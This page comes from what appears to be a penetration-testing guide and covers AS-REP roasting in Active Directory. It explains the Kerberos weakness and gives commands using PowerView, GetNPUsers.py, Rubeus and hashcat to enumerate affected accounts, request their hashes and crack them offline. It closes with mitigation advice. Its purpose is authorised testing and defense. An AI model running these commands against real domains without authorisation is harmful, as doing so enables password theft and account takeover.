[Home](../README.md) / [Active Directory](README.md) / Active Directory: Kerberos

# AS-REP roasting

| Reference | Details |
|---|---|
| **Summary** | Accounts without Kerberos pre-authentication return data that can be cracked offline. |
| **Impact** | Offline recovery of a user's password, even without a domain account. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-521](https://cwe.mitre.org/data/definitions/521.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | GetNPUsers.py, Rubeus, Hashcat |
| **Remediation** | Require Kerberos pre-authentication for all accounts. |
| **Practice** | 1 step-by-step test |

**On this page:** [What it is](#what-it-is) · [Why it works](#why-it-works) · [Tests](#tests) · [Reading the results](#reading-the-results) · [Mitigation](#mitigation)

## What it is

Normally a user proves the password before the DC sends a ticket. If **Do not require Kerberos preauthentication** is set, the DC sends encrypted data to anyone who asks. No SPN is needed.

## Why it works

In a normal login, the client encrypts the time with its password key. The KDC answers only if this is correct. Without this step, the KDC answers everybody, and a part of the answer is encrypted with the user's password key. That part can be tested offline.

The difference to Kerberoasting: here the password of a **user** is tested, no SPN is needed, and a list of names can be enough.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Find and test affected accounts</b></summary>

**Goal:** Find accounts with the setting and check their passwords.

**Method:** List the accounts, request the data and test it offline.

**Steps**

1. With an account on Windows:

```powershell
Get-DomainUser -PreauthNotRequired | Select samaccountname,useraccountcontrol
```

2. From Linux, with a list of names and no account:

```bash
GetNPUsers.py example.local/ -dc-ip DC_IP -no-pass -usersfile valid-users.txt -format hashcat -outputfile asrep.txt
```

3. Or with Rubeus:

```cmd
Rubeus.exe asreproast /user:USER /nowrap /format:hashcat
```

4. Test offline:

```bash
hashcat -m 18200 asrep.txt wordlist.txt
```

5. Report the setting even if the password is not found.

</details>

## Reading the results

- `$krb5asrep$23$` at the start of a line is the result for one affected account.
- `UF_DONT_REQUIRE_PREAUTH` not set means that the account is safe.
- A person with `GenericWrite` on an account can turn the setting on. Look for it in [weak permissions](17-acl-abuse.md).

## Mitigation

- Remove the setting from all accounts.
- Use long passwords where an old application needs it.
- Review the setting regularly.

---

Previous: [Kerberoasting](13-kerberoasting.md) | Next: [Ticket and hash attacks](15-ticket-attacks.md)
